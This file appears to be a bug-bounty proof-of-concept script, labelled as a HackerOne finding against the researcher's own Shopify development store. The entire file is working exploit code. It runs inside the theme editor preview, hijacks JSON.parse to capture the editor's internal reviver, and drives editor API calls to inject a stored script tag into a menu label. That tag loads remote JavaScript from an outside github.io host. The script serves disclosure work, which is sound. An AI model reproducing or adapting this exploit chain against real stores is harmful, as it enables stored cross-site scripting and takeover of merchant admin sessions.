// Security test, finding 6069, own development store xenoids-sh4-b only (HackerOne: xenoids). Loaded by a menu title.
// Does nothing on a normal store page: it only acts inside the theme canvas preview. canvas.js?c is the control: everything except the write.
(() => {
  const control = /\?c$/.test(document.currentScript.src);
  if (self.zqA || top === self || location.origin !== 'https://editor.shopifycdn.com' || !/shop=xenoids-sh4-b\.myshopify\.com/.test(location.search)) return;
  self.zqA = 1;
  try { navigator.serviceWorker.getRegistrations().then(a => a.forEach(r => r.unregister())); } catch (e) {} // test browser only: lets the next preview load
  const log = [], say = x => { log.push(x); try { top.postMessage({ zqlog: x, control }, 'https://admin.shopify.com'); } catch (e) {} };
  const S = t => new Promise(r => setTimeout(r, t)), P = JSON.parse; let rev = null;
  JSON.parse = function (t, f) { if (typeof f === 'function' && !rev) rev = f; return P.apply(JSON, arguments); };   // the editor's channel hands over its reviver
  const VALUE = 'Shop all&lt;script src=https://xenoids.github.io/poc/p/nb76wpi8zt/p.js&gt;&lt;/script&gt;';
  const find = text => { let hit = null; const n = {}, txt = v => v == null ? '' : typeof v.props === 'string' ? v.props : (v.__k || []).map(txt).join('');
    const see = v => { if (!v || typeof v !== 'object') return; const p = v.props; if (p && p.kind === 'setting') { const i = n[p.address] || 0; n[p.address] = i + 1; if (!hit && txt(v).trim() === text) hit = { address: p.address, i, v: p.metadata.richText.renderVersion }; } (v.__k || []).forEach(see); };
    see(document.body.__k); return hit; };
  (async () => {
    say('script runs on ' + location.origin);
    for (let i = 0; i < 80 && !(self.__shopifyRenderPartials && document.body && find('Shop all')); i++) await S(250);
    try { Promise.resolve(self.__shopifyRenderPartials([], {})).catch(() => {}); } catch (e) {}
    for (let i = 0; i < 40 && !rev; i++) await S(100);
    if (!rev) return say('no reviver');
    const api = rev('', { '@M': 'x#0' }), call = (m, ...a) => api['sharedWorkerModel.' + m](...a);
    await call('selection.clearSelection'); say('the editor answers calls');
    const f = find('Shop all'); if (!f) return say('no label'); const id = crypto.randomUUID();
    await call('selection.enterRichTextEditing', { rteSessionId: id, editSource: { kind: 'setting', address: f.address, renderVersion: f.v }, siblingIndex: f.i, parentSelection: null }, 'primary');
    await S(200); say('edit session opened on ' + f.address);
    if (!control) { await call('theme.edits.inline', { rteSessionId: id, value: VALUE, displayValue: VALUE, final: true }); say('theme.edits.inline sent'); }
    await call('selection.clearSelection'); say('done');
  })().catch(e => say('ERR ' + (e && e.message || e)));
})();
